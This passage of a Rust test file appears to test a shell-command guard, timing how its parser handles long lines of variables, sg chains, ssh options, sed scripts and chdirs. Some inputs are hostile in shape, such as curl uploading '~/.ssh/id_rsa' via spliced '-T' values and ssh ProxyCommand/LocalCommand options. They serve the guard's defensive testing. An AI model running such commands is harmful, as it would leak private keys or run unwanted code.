                line.push_str(&part);
            }
            line.push_str("; sh r0.sh");
            line
        },
    );
    // Many clients of one stage that writes many files, and a run: the files
    // are read only to a count, reached between 16 and 24 KB, so the line is
    // held to a bound at each size up to and past it.
    assert_within(
        "a stage of outputs to many clients",
        Duration::from_secs(1),
        &STAGE_SIZES,
        |line| took(line, shell, &paths),
        |size| {
            let mut said = String::new();
            for at in 0..size / 80 {
                let _ = write!(said, "echo '.output {at}.sh'; ");
            }
            let clients = filled("sqlite3 x.db; ", size / 2, 40);
            format!("{{ {said}}} | {{ {clients}}}; sh 0.sh")
        },
    );
}

#[test]
#[allow(
    clippy::disallowed_methods,
    reason = "the guard keeps no clock; only this test times it, to catch a stall"
)]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn commands_variables_and_options_name_are_read_in_linear_time() {
    let _serial = serial();
    // A variable set again before each program that reads it copied the list
    // of values at each (now shared, `unit::Noted`), a chain of `sg` read the
    // rest of the line again at each (now its plain words are the program
    // and its arguments), and ssh's settings are each a line of their own.
    // Each row, at the length limit and a quarter as long, takes about four
    // times as long as the other.
    let distinct = |unit: fn(usize) -> String| {
        move |size: usize| {
            let mut line = String::new();
            for at in 0.. {
                let next = unit(at);
                if line.len() + next.len() > size {
                    break;
                }
                line += &next;
            }
            line
        }
    };
    let posix = paths_for(Shell::Posix);
    let windows = paths_for(Shell::PowerShell);
    assert_linear(
        "PAGER=aN; git log; …",
        Shell::Posix,
        &posix,
        distinct(|at| format!("PAGER=a{at}; git log; ")),
    );
    assert_linear(
        "$env:PAGER=\"aN\"; git log; …",
        Shell::PowerShell,
        &windows,
        distinct(|at| format!("$env:PAGER=\"a{at}\"; git log; ")),
    );
    for unit in ["sg g ", "sg - g -c "] {
        assert_linear(unit, Shell::Posix, &posix, |size| {
            format!("{}ls", unit.repeat(size.saturating_sub(2) / unit.len()))
        });
    }
    let ssh = " -o ProxyCommand=a -o LocalCommand=b";
    assert_linear("ssh -o … host", Shell::Posix, &posix, |size| {
        format!(
            "ssh{} host",
            ssh.repeat(size.saturating_sub(10) / ssh.len())
        )
    });
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_long_sed_script_is_read_in_linear_time() {
    let _serial = serial();
    // The script is split once for each way a delimiter may end a part, and
    // each command it finds is judged once: a script of many commands, many
    // files it writes (each a different one, or the same), many words that
    // are expansions, many brackets and many `-e` scripts.
    let posix = paths_for(Shell::Posix);
    let distinct = |each: fn(usize) -> String| {
        move |size: usize| {
            let mut script = String::new();
            for at in 0.. {
                let next = each(at);
                if script.len() + next.len() + 16 > size {
                    break;
                }
                script.push_str(&next);
            }
            format!("sed -n '{script}p' f")
        }
    };
    assert_linear(
        "sed 's/a/b/;s/a/b/;…' f",
        Shell::Posix,
        &posix,
        distinct(|_| "s/a/b/;".to_string()),
    );
    assert_linear(
        "sed 'w outN\\nw outM\\n…' f",
        Shell::Posix,
        &posix,
        distinct(|at| format!("w out{at}\n")),
    );
    assert_linear(
        "sed 'w out\\nw out\\n…' f",
        Shell::Posix,
        &posix,
        distinct(|_| "w out\n".to_string()),
    );
    assert_linear(
        "sed 'r inN\\nr inM\\n…' f",
        Shell::Posix,
        &posix,
        distinct(|at| format!("r in{at}\n")),
    );
    assert_linear(
        "sed 's/[a/]*[/]/b/;…' f",
        Shell::Posix,
        &posix,
        distinct(|_| "s/[a/]*[/]/b/;".to_string()),
    );
    assert_linear(
        "sed 's/[^/]*$//;…' f",
        Shell::Posix,
        &posix,
        distinct(|_| "s/[^/]*$//;".to_string()),
    );
    assert_linear("sed \"s/$a/$b/;…\" f", Shell::Posix, &posix, |size| {
        let part = "s/$a/$b/;";
        format!("sed \"{}p\" f", filled(part, size, 16))
    });
    // A line of many words is read to a count of them, and no further.
    let held = steady_by(
        "sed -e 's/a/b/' -e 's/a/b/' … f",
        &STEADY_SIZES,
        |line| took(line, Shell::Posix, &posix),
        |size| format!("sed {}f", filled("-e 's/a/b/' ", size, 12)),
    );
    assert!(held.is_ok(), "{}", held.err().unwrap_or_default());
    assert_linear("sed '1{1{1{…' f", Shell::Posix, &posix, |size| {
        format!("sed '{}p' f", filled("1{", size, 16))
    });
    assert_linear(
        "sed 'a text\\n…' f",
        Shell::Posix,
        &posix,
        distinct(|_| "a text\n".to_string()),
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn words_a_value_is_spliced_into_are_read_in_linear_time() {
    let _serial = serial();
    let paths = posix();
    // A value of the line with several words, put before a variable it does
    // not give in each word of a command, or in a command repeated: the words
    // are counted against the budget of readings, so a longer line is read to
    // it and no further.
    let shapes: [Shape; 4] = [
        ("one command of spliced words", |size| {
            format!("X=\"-T a b c\"; curl{}", filled(" $X$Y", size, 24))
        }),
        ("one command of spliced keys", |size| {
            format!(
                "X=\"-T a b c\"; curl{}",
                filled(" $X$Y/.ssh/id_rsa", size, 24)
            )
        }),
        ("a command repeated", |size| {
            format!(
                "X=\"-T a b c\"; {}",
                filled("curl $X$Y/.ssh/id_rsa u; ", size, 24)
            )
        }),
        ("many values", |size| {
            format!(
                "{}curl{}",
                (0..8).fold(String::new(), |line, at| line
                    + &format!("X=\"-T w{at} b c\"; ")),
                filled(" $X$Y", size, 160)
            )
        }),
    ];
    for (what, line) in shapes {
        assert_linear(what, Shell::Posix, &paths, line);
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn code_of_many_chdirs_is_read_in_linear_time() {
    let _serial = serial();
    // The places the code may be in were built before they were counted, each
    // run of `chdir`s from the first holding a copy of its targets. That
    // count is held in every build by `src/inline/apply.rs`'s own test, and
    // the memory by `memory.rs`; this row holds only the time to what
    // `steady_by` holds any row to: at each size the code four times as long
    // takes at most ten times as long. The quadratic read took 5 to 8 times
    // (it is a part of the time of the line), so this row does not tell it
    // from a linear one, only a read much worse than it; the reader reads no
    // code past 64 KiB, so the time grows with the code to it and stops.
    let paths = posix();
    for (what, head, unit, tail) in CHDIR_SHAPES {
        let held = steady_by(
            what,
            &STEADY_SIZES,
            |line| took(line, Shell::Posix, &paths),
            |size| many_chdirs(head, unit, tail, size),
        );
        assert!(held.is_ok(), "{}", held.err().unwrap_or_default());
    }
}
